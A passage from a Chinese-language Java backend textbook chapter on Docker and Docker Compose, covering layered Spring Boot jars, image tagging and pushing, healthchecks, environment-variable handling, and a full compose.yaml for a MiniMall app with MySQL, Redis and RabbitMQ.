**时区**。第 13 章约定应用与数据库统一使用 UTC。 TZ=UTC 设置操作系统层面的时区（影响 date 命令以及非 Java 程序）， -Duser.timezone=UTC 直接固定 JVM 的默认时区，两者是双保险。笔者本机的系统时区是 UTC+8（与北京时间相同），不加参数启动时，日志时间形如 2026-11-02T09:31:25.885+08:00 ；加上之后 形如 2026-11-02T01:29:59.855Z （两次启动只相隔一分多钟），偏移量从 +08:00 变成了代表 UTC 的 Z ， 小时数相应少了 8。

**编码**。从 JDK 18 开始（JEP 400）， file.encoding 的默认值固定为 UTF-8，不再取决于操作系统，所以 Java 21 不需要再写 -Dfile.encoding=UTF-8 。笔者在系统编码为 Cp1252 的 Windows 上执行 java - XshowSettings:properties -version ，看到的仍是 file.encoding = UTF-8 ，而 native.encoding 和 stdout.encoding 是 Cp1252 。后两者取决于系统的区域设置（locale），影响文件名和控制台输出。 eclipse-temurin 镜像已经设置了 LANG='en\_US.UTF-8' 和 LC\_ALL='en\_US.UTF-8' ，日志里的中文不会乱 码；如果换成没有设置 locale 的精简基础镜像，补一行 ENV LANG=C.UTF-8 。

### 51.10.5 在本机验证 Dockerfile 中的每一步

笔者写作的电脑上没有 Docker，但 Dockerfile 里的每一步都可以在本机原样执行，以此证明命令本身是对 的：

1. **构建阶段**：用空的本地仓库依次执行 mvn -B -q dependency:resolve dependency:resolve-plugins （只有 pom.xml ）和 mvn -B -q package -DskipTests （加入 src/ 后），得到 42,588,020 字节的 target/minimall.jar ；在正常环境下执行 mvn package 时，4 个单元测试全部通过。
2. **运行阶段**：把 jar 复制为 app.jar ，设置与 Dockerfile 相同的 JAVA\_TOOL\_OPTIONS ，并用 51.13 节 compose.yaml 中的同名环境变量把数据库和 RabbitMQ 指向教材专用的 MySQL 8.4.11 与 RabbitMQ 4.1.8，端口改为 18051，执行 java -jar app.jar 。日志的真实输出（节选，第一行按页面宽度折行， 后两行省略了进程号、线程名和类名）：

Picked up JAVA\_TOOL\_OPTIONS: -XX:MaxRAMPercentage=75.0 -XX:+ExitOnOutOfMemoryError -Duser.timezone=UTC

... 2026-11-02T01:30:07.674Z INFO ... Tomcat started on port 18051 (http) with context path '/'

3. **健康检查**：执行 compose.yaml 中 app 服务健康检查的同一条命令（只换了端口），返回 UP，退出码 0：

**Shell**

curl -fsS http://localhost:18051/actuator/health/readiness

{"status":"UP","components":{"db":{"status":"UP","details":{"database":"MySQL","validationQuery": "isValid()"}},"readinessState":{"status":"UP"}}}

4. 不用 JAVA\_TOOL\_OPTIONS 、直接执行 java -XX:MaxRAMPercentage=75.0 -jar app.jar ，同样正常启动， GET /api/products/1 返回种子数据中的“星辰 X1 智能手机”。验证完毕后停止了进程。

| Java 后端开发完整自学教材 · 第四卷 |  | 第 51 章 Docker 与 Docker Compose |
| --- | --- | --- |
| 础镜像自带的标准命令。 |  |  |
| **51.10.6 分层 jar 与 Buildpacks**  | **ADVANCED** |  |

51.10.1 节的镜像有一个可以优化的地方： app.jar 这一层约 40 MB，而其中真正每次都变的只是你自己的 几十个类，绝大部分是很少变化的依赖。每次发布都要重新推送、拉取这 40 MB。

第 30 章提到过，fat jar 中有一个 BOOT-INF/layers.idx ，它把 jar 的内容划分为四层。用 Spring Boot 的 **tools 模式**查看（真实输出）：

**Shell**

java -Djarmode=tools -jar app.jar list-layers

dependencies spring-boot-loader

snapshot-dependencies application

四层依次是：正式发布的依赖、Spring Boot 的启动器、 -SNAPSHOT 版本的依赖、你自己的类和配置文件， 越往后变化越频繁。 extract --layers 按层解压：

**Shell**

java -Djarmode=tools -jar app.jar extract --layers --destination extracted

笔者解压后的真实结果： dependencies/lib/ 中有 67 个 jar，共 42,358,290 字节； application/ 中只有一 个 15,309 字节的 app.jar （解压出的应用 jar 与原 jar 同名；下面的 Dockerfile 解压的是 minimall.jar ， 所以入口写 /app/minimall.jar ）；另外两层是空目录。这个 app.jar 只包含应用自己的类，它的清单文件 里 Main-Class 直接就是 com.example.minimall.MiniMallApplication ，并用 Class-Path 列出了 lib/ 下的 全部依赖，所以不再需要 Spring Boot 的启动器。按层复制进镜像，每层一条 COPY ：

**ch51-docker/Dockerfile.layered（节选）** **Dockerfile** RUN mvn -B -q package -DskipTests \\

 && java -Djarmode=tools -jar target/minimall.jar extract --layers --destination extracted FROM eclipse-temurin:21-jre

WORKDIR /app COPY --from=build /workspace/extracted/dependencies/ ./

COPY --from=build /workspace/extracted/spring-boot-loader/ ./ COPY --from=build /workspace/extracted/snapshot-dependencies/ ./

COPY --from=build /workspace/extracted/application/ ./ ENTRYPOINT \["java", "-jar", "/app/minimall.jar"\]

只改业务代码时，前三层的内容不变，构建、推送、拉取的都只有最后那 15 KB。笔者把四个目录按同样的顺 序合并到一个目录后执行 java -jar app.jar ，应用正常启动，readiness 返回 UP，证明这种布局可以直接 运行。Spring Boot 官方文档的示例 Dockerfile 也采用这种方式，并且说明这种布局对 CDS 和 AOT 缓存 （加快启动的 JVM 特性）友好。

另一条路是 **Cloud Native Buildpacks**：完全不写 Dockerfile，由 Spring Boot 的 Maven 插件调用构建器 自动生成分层镜像：

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**Shell**

mvn spring-boot:build-image -Dspring-boot.build-image.imageName=minimall:1.0.0

Spring Boot 3.5 默认使用的构建器是 paketobuildpacks/builder-noble-java-tiny ，它会自动选择与项目相 同版本的 JRE、设置内存参数、以非 root 用户运行。代价是需要本机有 Docker 守护进程、构建过程不如 Dockerfile 直观、定制要通过构建器的环境变量完成。团队里没有人熟悉 Dockerfile、又希望得到一份遵循 最佳实践的镜像时，它是很好的选择；本书仍以 Dockerfile 为主，因为它是理解镜像的基础，也是面试最常 考的内容。

### 51.11 构建、打标签与推送镜像 MUST KNOW

### 在工程根目录执行：

**Shell**

docker build -t minimall:1.0.0 .

### -t 指定“名字:标签”。BuildKit 会显示每一步的执行情况，第一次构建的示例输出（节选，省略了耗时 列）：

\[+\] Building (16/16) FINISHED =\> \[internal\] load build definition from Dockerfile

 =\> \[internal\] load metadata for docker.io/library/eclipse-temurin:21-jre =\> \[internal\] load metadata for docker.io/library/maven:3.9-eclipse-temurin-21

 =\> \[internal\] load .dockerignore =\> \[internal\] load build context

 =\> =\> transferring context: 14.85kB =\> \[build 1/6\] FROM docker.io/library/maven:3.9-eclipse-temurin-21@sha256:...

 =\> \[build 2/6\] WORKDIR /workspace =\> \[build 3/6\] COPY pom.xml .

 =\> \[build 4/6\] RUN mvn -B -q dependency:resolve dependency:resolve-plugins =\> \[build 5/6\] COPY src ./src

 =\> \[build 6/6\] RUN mvn -B -q package -DskipTests =\> \[stage-1 2/4\] WORKDIR /app

 =\> \[stage-1 3/4\] RUN groupadd --system minimall && useradd --system --gid minimall ... =\> \[stage-1 4/4\] COPY --from=build /workspace/target/minimall.jar app.jar

 =\> exporting to image

### transferring context: 14.85kB 对应 51.9.4 节统计的上下文大小（示例数值，实际显示的字节数可能略有

### 出入）。只修改一个 Java 文件后再次构建，前面几步显示为 CACHED （示例输出，节选）：

 =\> CACHED \[build 2/6\] WORKDIR /workspace =\> CACHED \[build 3/6\] COPY pom.xml .

 =\> CACHED \[build 4/6\] RUN mvn -B -q dependency:resolve dependency:resolve-plugins =\> \[build 5/6\] COPY src ./src

 =\> \[build 6/6\] RUN mvn -B -q package -DskipTests

### 这就是 51.9.3 节那张表格的真实样子。构建好的镜像可以用 docker image history minimall:1.0.0 查看每

### 一层的大小与来源。要把镜像交给服务器或同事，需要推送到镜像仓库。镜像名中的仓库地址和命名空间决定 了它会被推送到哪里，所以推送之前先用 docker tag 起一个带仓库前缀的名字（不会复制镜像，只是多一个 名字指向同一个镜像）：

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**Shell**

`# Docker Hub`_：命名空间是你的用户名_ `docker login`

```
docker tag minimall:1.0.0 yourname/minimall:1.0.0docker push yourname/minimall:1.0.0
```

`# GitHub Container Registry`_：用具有_`  write:packages  `_权限的个人访问令牌登录_ `echo` "`$CR_PAT`"`  | docker login ghcr.io -u yourname --password-stdin `

```
docker tag minimall:1.0.0 ghcr.io/yourname/minimall:1.0.0docker push ghcr.io/yourname/minimall:1.0.0
```

**阿里云容器镜像服务（ACR）**的流程相同：先在控制台创建命名空间和镜像仓库，再按控制台“访问凭证” 页面给出的登录地址执行 `docker login` ，镜像名形如 \<登录地址`>/<`命名空间`>/minimall:1.0.0` 。登录地址与 地域、实例类型有关，以控制台显示的为准；在同地域的阿里云服务器上可以使用专有网络（VPC）地址拉 取，速度更快。服务器上部署时只需要 `docker pull` 对应的镜像名。第 53 章会让 GitHub Actions 在每次合 并代码后自动完成构建与推送。

**最佳实践** **镜像标签的命名**

- 用语义化版本号 `1.0.0` ，或者“版本号 + Git 提交的短哈希”（如 `1.0.0-3f2a9c1` ），一眼就能对 应到代码。
- **已经发布的标签永远不要覆盖**。 `1.0.0` 一旦推送就固定下来，修复问题发布 `1.0.1` 。服务器出问题 时，你才能确定它运行的到底是哪一份代码，回滚时也只需要换回上一个标签。
- `latest` 可以额外打上方便试用，但部署脚本和 `compose.yaml` 中永远写明确的版本号。
- 在 Apple 芯片的 Mac 上构建、要部署到 x86 服务器的镜像，加上 `--platform linux/amd64` ；需要 同时支持两种架构时用 `docker buildx build --platform linux/amd64,linux/arm64 --push` （51.14 节的 `exec format error` ）。

**常见错误** **push 时提示 requested access to the resource is denied** **错误写法**： `docker build -t minimall:1.0.0 .` 之后直接 `docker push minimall:1.0.0` 。 **后果**：推送被拒绝，提示 `denied: requested access to the resource is denied` 。没有仓库前缀的 `minimall` 会被当作 Docker Hub 上的 `docker.io/library/minimall` ， `library` 是官方镜像的命名空 间，你没有权限往里推。没有登录、令牌缺少写权限时，也会看到类似的拒绝提示。 **正确做法**：先 `docker login` 到目标仓库，再用 `docker tag` 打上“仓库地址/你的命名空间/镜像名:标 签”，推送这个新名字。

### 51.12 Docker Compose MUST KNOW

### 51.12.1 为什么需要 Compose

51.8 节用 `docker run` 启动了 MySQL 和应用，已经要写两段很长的命令；加上 Redis、RabbitMQ，就是四 段，还要记住“先建网络、先启动数据库、等它就绪再启动应用”的顺序。命令散落在文档里，每个人敲出来 的参数都可能不一样，这又回到了环境不一致的老问题。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**Docker Compose** 用一个 YAML 文件（默认名 `compose.yaml` ）**声明**整套环境由哪些服务组成、每个服务用 什么镜像、怎样配置、彼此之间的依赖关系，然后一条 `docker compose up` 按依赖顺序创建网络、数据卷和 容器。这个文件和代码一起提交到 Git，环境本身也就有了版本管理。

**通俗理解** **口头吩咐与施工图纸** 一条条 `docker run` 像是对装修师傅的口头吩咐：“先砌这面墙，等它干了再装门，门要 2 米高……”， 换一个师傅就得重说一遍，还容易漏。 `compose.yaml` 像一张画好的施工图纸：墙在哪、门多高、先做什 么后做什么都标在图上，谁拿到图纸都能施工出同样的房子。准确地说，Compose 是**声明式** **（Declarative）**的：你描述“期望的最终状态”，由 Compose 计算需要创建、重建或删除哪些容 器； `docker run` 是**命令式（Imperative）**的：你一步步告诉 Docker 做什么。

### 51.12.2 compose.yaml 的结构

先看一个只有两个服务的简化版本，理解骨架：

`compose.yaml`**（简化示例）** **YAML** `name:` `demo`

```
services:  mysql:
    image: mysql:8.4    environment:
      MYSQL_ROOT_PASSWORD: root123      MYSQL_DATABASE: minimall
    volumes:
      - mysql-data:/var/lib/mysql
  app:
    build: .
    ports:
      - "8080:8080"
    environment:
      DB_URL: jdbc:mysql://mysql:3306/minimall
    depends_on:      - mysql
volumes:
  mysql-data:
```

顶层只有几个元素： `name` 是**项目名**； `services` 下每一项是一个**服务（Service）**，服务名（这里的 `mysql` 、 `app` ）同时就是容器在网络中的主机名； `volumes` 声明命名卷；需要时还有 `networks` （自定义网 络）、 `secrets` 、 `configs` 。Compose 用项目名给资源命名：容器叫 `demo-mysql-1` 、 `demo-app-1` （末尾的 数字是副本编号），网络叫 `demo_default` ，数据卷叫 `demo_mysql-data` 。不写 `name` 时，项目名取 `compose.yaml` 所在目录的名字。服务中最常用的属性：

| **属性** | **作用** | **对应的 docker run 参数** |
| --- | --- | --- |
| `image` | 使用的镜像 | 镜像名 |
| `build` | 从 Dockerfile 构建镜像，值是构建上下文目录 | `docker build` |
| `ports` | 端口映射，写成带引号的字符串 | `-p` |

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

| **属性** | **作用** | **对应的 docker run 参数** |
| --- | --- | --- |
| `environment` / `env_file` | 环境变量 / 从文件读取环境变量 | `-e` / `--env-file` |
| `volumes` | 命名卷或绑定挂载 | `-v` |
| `networks` | 加入哪些网络，不写则加入项目的默认网络 | `--network` |
| `depends_on` | 依赖哪些服务、等到什么条件才启动 | 无，需要自己控制顺序 |
| `healthcheck` | 健康检查 | `--health-cmd` 等 |
| `restart` | 重启策略： `"no"` 、 `always` 、 `on-failure` 、 `unless-stopped` | `--restart` |
| `command` | 覆盖镜像的 CMD | 镜像名后面的参数 |

`ports` 中的 `"8080:8080"` 一定要加引号：Compose 官方文档提醒， `HOST:CONTAINER` 这种形式不加引号时可 能被 YAML 解析成六十进制数字。 `restart: "no"` 同样要加引号，否则 `no` 可能被当成布尔值。需要隔离网 络时，可以声明多个网络，让数据库只加入后端网络：

**YAML**

```
services:  app:
    networks: [frontend, backend]  mysql:
    networks: [backend]networks:
  frontend:  backend:
```

**版本说明** **不要再写 version 字段** 旧教程的 Compose 文件第一行常常是 `version: "3.8"` 。现在的 Docker Compose 遵循 **Compose** **Specification**， `version` 顶层字段已经过时，写了也会被忽略，并在执行时打印一条“该属性已过时” 的警告，本书的 `compose.yaml` 都不写它。命令也从早年 Python 编写的 `docker-compose` （Compose v1，已停止维护）变成了 Docker CLI 的插件 `docker compose` 。插件的版本号在 v2 之后直接跳到了 v5 （官方说明是为了避免与旧的 `2.x` 、 `3.x` 文件格式版本混淆），笔者写作时的最新版本是 v5.6.1。文件 名推荐 `compose.yaml` ， `docker-compose.yml` 等旧名字仍然可以被识别。

### 51.12.3 启动顺序：depends\_on 与 healthcheck

上面简化示例中的 `depends_on: - mysql` 是**短语法**，它只保证 mysql 容器**先被启动**，并不等它**准备好**。 MySQL 第一次启动要初始化数据目录、执行初始化脚本，需要十几到几十秒；应用容器却在 mysql 容器启 动后立刻开始启动，连接数据库时得到 `Communications link failure` 。“容器启动了”和“服务可以用了” 是两回事。

正确做法是给被依赖的服务定义**健康检查（Health Check）**，再用 `depends_on` 的**长语法**等待它变为健康：

**YAML**

```
services:  mysql:
    image: mysql:8.4    healthcheck:
      test: ["CMD", "mysqladmin", "ping", "-h", "127.0.0.1", "--silent"]
```

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose `interval:` `10s`

```
      timeout: 5s      retries: 10
      start_period: 30s  app:
    build: .
    depends_on:
      mysql:
        condition: service_healthy
```

`healthcheck` 的各个字段：

- `test` ：检查命令。列表的第一个元素是 `CMD` （直接执行后面的程序）或 `CMD-SHELL` （交给容器里的 `/bin/sh` 执行，可以用管道等 shell 语法）；写成字符串等价于 `CMD-SHELL` 。命令退出码为 0 表示健康， 1 表示不健康。
- `interval` ：两次检查的间隔； `timeout` ：单次检查的超时，超时算失败。
- `retries` ：连续失败多少次才判定为 `unhealthy` 。
- `start_period` ：启动宽限期，期间的失败不计入 `retries` ，但只要成功一次就立刻变为 `healthy` ； `start_interval` 设置宽限期内的检查频率（需要 Docker Engine 25 及以上）。
- 不写时的默认值与 Dockerfile 的 `HEALTHCHECK` 相同： `interval` 与 `timeout` 30 秒、 `retries` 3 次、 `start_period` 0 秒、 `start_interval` 5 秒。

容器的健康状态从 `starting` 开始，检查通过后变为 `healthy` ，连续失败达到 `retries` 次变为 `unhealthy` 。 `condition` 还有另外两个取值： `service_started` （等同于短语法）和 `service_completed_successfully` （等依赖的一次性任务成功执行完，例如数据库迁移）。加上健康检查后， `docker compose up -d` 的过程是 这样的（检查命令实际由 Docker 守护进程按 `interval` 在容器里执行，Compose 只是等待健康状态变化， 图中把两者合画成一个参与者）：

开发者 Docker Compose mysql 容器 app 容器

docker compose up -d

| 命令返回 | 创建并启动 |  |
| --- | --- | --- |
| 命令返回 | loop \[每 10 秒执行一次 test\]mysqladmin ping |  |
| 命令返回 | 初始化中，失败（宽限期内不计数）退出码 0，状态 healthy创建并启动 app |  |
| 命令返回 |  | 连接 mysql:3306 成功 |
| 命令返回 |  |  |

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**开发者思维** **健康检查不能代替应用自身的容错** `service_healthy` 只管**启动时**的顺序。系统运行起来以后，MySQL 也可能重启、网络也可能抖动，所 以应用本身仍然要能承受依赖暂时不可用：连接池会重新建立连接，非核心功能要能降级（本章工程中 Redis 故障时浏览计数只记一条 WARN，51.13 节），健康检查端点要如实报告状态。另外要注意， Docker 的重启策略只在容器**退出**时生效，容器变成 `unhealthy` 并不会被自动重启；能根据健康检查自 动重启容器的是 Kubernetes 的存活探针（51.16 节）。

### 51.12.4 环境变量：environment、env\_file 与 .env

Compose 里有三种和环境变量有关的写法，初学者最容易混淆：

| **写法** | **作用对象** | **说明** |
| --- | --- | --- |
| `environment:` | **容器** | 直接列出要注入容器的变量 |
| `env_file:` | **容器** | 从文件读取 `KEY=VALUE` ，注入容器；文件可以有多个，后面的覆盖前面的 |
| 项目目录下的 `.env` 文件 | **compose.yaml 本身** | 用来替换文件里的 `${`变量} 占位符，**不会**自动注入容器 |

第三种叫**变量插值（Interpolation）**。 `compose.yaml` 中可以引用变量，Compose 在解析文件时用 `.env` 文 件（以及执行命令的 shell 中的环境变量，后者优先）里的值替换它们：

| **语法** | **含义** |
| --- | --- |
| `${VAR}` | 取 VAR 的值；没有设置时替换为空字符串并打印警告 |
| `${VAR:-`默认值} | VAR 未设置或为空时使用默认值 |
| `${VAR:?`错误提示} | VAR 未设置或为空时直接报错退出，并显示提示文字 |
| `$$` | 一个普通的 $ 字符，不做替换，交给容器里的 shell 处理 |

`env_file` 的长语法可以把文件标记为可选：

**YAML** `services:`

```
  app:
    env_file:
```

 - `path:` `./app.local.env` `required:` `false` _# 文件不存在时忽略，适合每个人自己的本地覆盖_

同一个变量在多处出现时，容器里最终的值按这个顺序决定（前面的优先）： `docker compose run -e` 指定的 值、 `environment` 中的值、 `env_file` 中的值、镜像 Dockerfile 中 `ENV` 的值。

**常见错误** **以为 .env 里的变量会自动进入容器** **错误写法**：在 `.env` 中写了 `DB_PASSWORD=minimall123` ， `compose.yaml` 的 app 服务里却没有任何地方 引用它，然后奇怪应用为什么连不上数据库。

**后果**： `.env` 只参与 `compose.yaml` 的变量替换，容器的环境里根本没有 `DB_PASSWORD` 。应用用了 `application.yml` 中的默认值，或者干脆拿到空密码。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**正确做法**：在 `environment` 中显式引用： `DB_PASSWORD: ${DB_PASSWORD:?`请在`  .env  `中设置 `DB_PASSWORD}` ；或者用 `env_file` 把一个文件整体注入容器。排查时执行 `docker compose config` 查看 替换之后的最终配置，再用 `docker compose exec app env` 确认容器里实际有哪些变量（这两条命令都 会显示密码，不要截图外传）。

### 51.12.5 常用命令

### 所有命令都在 `compose.yaml` 所在的目录执行：

| **命令** | **作用** |
| --- | --- |
| `docker compose up -d` | 创建并在后台启动全部服务；配置或镜像有变化的服务会被重建 |
| `docker compose up -d --build` | 先重新构建有 `build` 的服务的镜像，再启动（改了 Java 代码后用） |
| `docker compose up -d --wait` | 启动后一直等到服务都处于运行或健康状态才返回 |
| `docker compose ps` | 查看本项目各容器的状态与端口（ `-a` 包括已停止的） |
| `docker compose logs -f app` | 跟踪某个服务的日志；不写服务名则合并显示全部服务 |
| `docker compose exec mysql bash` | 在运行中的服务容器里执行命令 |
| `docker compose stop` / `start` / `restart` | 停止、启动、重启容器，容器本身保留 |
| `docker compose down` | 停止并删除容器和网络，**保留**数据卷 |
| `docker compose down -v` | 同时删除 `volumes` 中声明的命名卷和匿名卷，数据清空 |
| `docker compose config` | 校验文件语法，打印变量替换后的最终配置 |
| `docker compose pull` | 拉取各服务镜像的最新版本 |

### `down` 与 `down -v` 只差一个参数，后果却完全不同：前者是“拆掉房子，家具留着”，后者是“连家具一起 扔掉”。

### 51.13 完整环境：Spring Boot + MySQL + Redis + RabbitMQ

**MUST KNOW**

### 51.13.1 拓扑与文件清单

### 现在把前面的知识组合起来，为 MiniMall 编写完整的本地环境。完整工程在 配套源码/章节示例`/ch51-` `docker/` ，应用部分刻意保持最小： `GET /api/products/{id}` 一次请求就会查询 MySQL、让 Redis 中的浏览 量加 1、向 RabbitMQ 发布一条浏览事件，正好检验四个服务是否真的连通了。拓扑如下：

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

开发者的浏览器与工具

127.0.0.1:3306 / 6379 / 5672 8080

/ 15672

网络 minimall\_default

| 中间件端口 |  | app |  | ./docker/mysql/init |
| --- | --- | --- | --- | --- |
| 只对本机开放 |  | minimall:local |  | 初始化 SQL，只读挂载 |
|  |  |  | mysql:3306 |  |
|  | rabbitmq:5672 | redis:6379 |  |  |
|  | rabbitmq | redis | mysql |  |
|  | rabbitmq:4.1-management | redis:7.4 | mysql:8.4 |  |

卷 rabbitmq-data 卷 redis-data 卷 mysql-data

### app 依赖三个中间件，并且要等它们都通过健康检查才启动。工程中与容器相关的文件：

| **文件** | **作用** |
| --- | --- |
| compose.yaml | 四个服务的编排（本节） |
| Dockerfile 、 .dockerignore | 应用镜像的构建（51.10 节） |
| .env.example | 变量模板，复制为 .env 使用； .env 写入 .gitignore 与 .dockerignore |
| docker/mysql/init/01-minimall-seed.sql | MySQL 首次初始化时自动执行，内容与第 20 章的 配套源码/sql/minimall-seed.sql 相同 |
| src/main/resources/application.yml | 应用的配置，用占位符接收环境变量 |

## 51.13.2 完整的 compose.yaml

**ch51-docker/compose.yaml** **YAML**

_# MiniMall 完整本地环境：应用 + MySQL 8.4 + Redis 7.4 + RabbitMQ 4.1（第 51.13 节逐行讲解）_ _# cp .env.example .env 第一次使用前复制变量文件_

_# docker compose up -d --build 构建应用镜像，并在后台启动全部服务_ _# docker compose ps 查看状态，等待全部变为 healthy_ _# docker compose logs -f app 跟踪应用日志_

_# docker compose down 删除容器和网络（数据卷保留）_ _# docker compose down -v 连同数据卷一起删除（数据库回到初始状态）_ name: minimall

services: mysql:

 image: mysql:8.4 restart: unless-stopped

 environment: MYSQL\_ROOT\_PASSWORD: ${MYSQL\_ROOT\_PASSWORD:?请在 .env 中设置 MYSQL\_ROOT\_PASSWORD} MYSQL\_DATABASE: minimall

 MYSQL\_USER: ${DB\_USERNAME:-minimall} MYSQL\_PASSWORD: ${DB\_PASSWORD:?请在 .env 中设置 DB\_PASSWORD} command:

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

 - --character-set-server=utf8mb4 - --collation-server=utf8mb4\_0900\_ai\_ci ports:

 - "127.0.0.1:3306:3306" volumes:

 - mysql-data:/var/lib/mysql - ./docker/mysql/init:/docker-entrypoint-initdb.d:ro healthcheck:

 _# 用 TCP（127.0.0.1）检查：初始化期间的临时实例不监听网络，不会被误判为健康_ test: \["CMD", "mysqladmin", "ping", "-h", "127.0.0.1", "--silent"\] interval: 10s

 timeout: 5s retries: 10

 start\_period: 30s

 redis: image: redis:7.4

| restart: | unless-stopped |
| --- | --- |
| command: |  \["redis-server", "--appendonly", "yes"\] |
| ports: |  |
| - | "127.0.0.1:6379:6379" |
| volumes: |  |
| - | redis-data:/data |

 healthcheck: test: \["CMD", "redis-cli", "ping"\] interval: 10s

 timeout: 3s retries: 5

 rabbitmq: image: rabbitmq:4.1-management

 restart: unless-stopped _# 固定主机名：RabbitMQ 的数据目录按节点名 rabbit@主机名 存放，重建容器后才能找回数据_ hostname: rabbitmq

 environment: RABBITMQ\_DEFAULT\_USER: ${RABBITMQ\_USERNAME:-minimall} RABBITMQ\_DEFAULT\_PASS: ${RABBITMQ\_PASSWORD:?请在 .env 中设置 RABBITMQ\_PASSWORD} ports:

 - "127.0.0.1:5672:5672" - "127.0.0.1:15672:15672"

 volumes: - rabbitmq-data:/var/lib/rabbitmq healthcheck:

 test: \["CMD", "rabbitmq-diagnostics", "-q", "check\_port\_connectivity"\] interval: 10s

 timeout: 10s retries: 10

 start\_period: 30s

 app: build: .

 image: minimall:local restart: unless-stopped

 environment: _# 主机名写服务名 mysql / redis / rabbitmq，而不是 localhost_ DB\_URL: jdbc:mysql://mysql:3306/minimall?serverTimezone=UTC&characterEncoding=utf8 DB\_USERNAME: ${DB\_USERNAME:-minimall} DB\_PASSWORD: ${DB\_PASSWORD:?请在 .env 中设置 DB\_PASSWORD} REDIS\_HOST: redis

 RABBITMQ\_HOST: rabbitmq RABBITMQ\_USERNAME: ${RABBITMQ\_USERNAME:-minimall}

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

 RABBITMQ\_PASSWORD: ${RABBITMQ\_PASSWORD:?请在 .env 中设置 RABBITMQ\_PASSWORD} ports:

 - "8080:8080" depends\_on:

 mysql: 

| condition: | service\_healthy |
| --- | --- |
| redis: |  |
| condition: | service\_healthy |
| rabbitmq: |  |
| condition: | service\_healthy |

 healthcheck: test: \["CMD", "curl", "-fsS", "http://localhost:8080/actuator/health/readiness"\] interval: 10s

 timeout: 5s retries: 6

 start\_period: 60s _# 比应用的优雅停机时间（20 秒）更长，避免 docker stop 在等待中途强制杀进程_

 stop\_grace\_period: 30s deploy:

 resources: limits:

 memory: 1g _# 与 -XX:MaxRAMPercentage=75.0 配合：最大堆约 768 MB_

volumes: mysql-data:

 redis-data: rabbitmq-data:

### .env.example 只有五个变量，复制为 .env 后才能启动：

**ch51-docker/.env.example（去掉注释）** **Properties**

MYSQL\_ROOT\_PASSWORD=root-local-only DB\_USERNAME=minimall

DB\_PASSWORD=minimall123 RABBITMQ\_USERNAME=minimall

RABBITMQ\_PASSWORD=minimall123

## 51.13.3 逐段解释

### 文件头与 name: minimall 。注释写明了常用命令，接手的人打开文件就知道怎么用。固定项目名后，无论工

### 程目录叫什么，容器名都是 minimall-mysql-1 这样的形式，文档和命令可以写死。

### mysql 服务：

- environment ：四个变量都是 MySQL 镜像约定的初始化参数（51.5.1 节）。密码使用 ${VAR:?提 示} ： .env 不存在或漏写时， docker compose up 会立刻失败，错误信息中包含 required variable MYSQL\_ROOT\_PASSWORD is missing a value: 请在 .env 中设置 MYSQL\_ROOT\_PASSWORD ，而不是带着空密码 启动。用户名用 ${VAR:-默认值} ，不写也能工作。
- command ：Compose 的 command 替换镜像的 CMD，作为参数交给镜像的入口脚本，再由入口脚本传给 mysqld 。这两个参数恰好等于 MySQL 8.4 的默认值，显式写出来是为了让字符集不依赖默认值，也和第 20 章“统一使用 utf8mb4”的约定对应。时区不用设置：容器的系统时区默认就是 UTC（第 13 章）。
- ports: "127.0.0.1:3306:3306" ：只让本机的 MySQL 客户端和 IDE 能连上；app 容器通过网络直接访

### 问，不经过这个映射。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

- `volumes` ： `mysql-data` 是命名卷，保存数据； `./docker/mysql/init` 以只读方式绑定挂载到镜像约定的 `/docker-entrypoint-initdb.d` 目录。入口脚本在**数据目录为空的第一次启动时**，按文件名的字母顺序执 行这里的 `.sh` 、 `.sql` 、 `.sql.gz` 等文件， `.sql` 默认导入 `MYSQL_DATABASE` 指定的库。所以多个脚本通常 用 `01-` 、 `02-` 这样的前缀控制顺序。
- `healthcheck` ： `mysqladmin ping` 检查服务器是否在运行。这里有两个细节。第一， `-h 127.0.0.1` 强制走 TCP：入口脚本执行初始化脚本时，先用 `--skip-networking` 启动一个**只监听 socket、不监听网络**的临 时实例，初始化完成后再启动正式实例；如果用默认的 socket 连接检查，临时实例就会被误判为健康， app 可能在初始化脚本执行到一半时就开始连接。第二，命令里没有写用户名和密码：按 MySQL 官方文 档，只要服务器在运行， `mysqladmin ping` 即使认证失败也返回 0。笔者在本机的 MySQL 8.4.11 上验证 过：密码错误时输出 `Access denied` ，退出码仍是 0；端口上没有服务时退出码为 1。这样健康检查既准 确，又不会把密码暴露在容器的进程列表中。 `start_period: 30s` 给首次初始化留出时间。

**redis 服务**： `command` 以 `--appendonly yes` 开启 AOF 持久化（第 44 章），数据写入 `/data` ，由命名卷 `redis-data` 保存，浏览量在容器重建后仍然存在。 `redis-cli ping` 在容器内连接本机的 Redis，返回 `PONG` 。本地环境没有设置密码，端口只对本机开放；部署到服务器时必须设置密码并且不映射端口（练习 51-11 会为它加上密码）。

**rabbitmq 服务**：

- `rabbitmq:4.1-management` 是带管理插件的版本，浏览器访问 `http://localhost:15672` 可以看到连接和 队列。
- `hostname: rabbitmq` ：RabbitMQ 把数据存放在以**节点名** `rabbit@`主机名 命名的目录下。不固定主机名 时，每次重建容器主机名都会变成新的容器 ID，RabbitMQ 会以为自己是一个新节点，数据卷里的旧数 据就“找不到”了。
- `RABBITMQ_DEFAULT_USER` / `RABBITMQ_DEFAULT_PASS` ：首次启动时创建的管理员账号。和 MySQL 一样，**只** **在数据库为空时生效**，之后修改它们不会改变已有用户的密码。
- 健康检查用 `rabbitmq-diagnostics -q check_port_connectivity` ，它尝试连接节点的每一个监听端口， 比只检查进程是否存活更可靠。笔者在本机的 RabbitMQ 4.1.8 上执行的真实输出：

```
Will connect to localhost:15672Will connect to localhost:25672
Will connect to localhost:5672
Successfully connected to ports 5672, 15672, 25672 on node rabbit@localhost (using node hostnameresolution)
```

退出码为 0。在容器中节点名会是 `rabbit@rabbitmq` 。 **app 服务**：

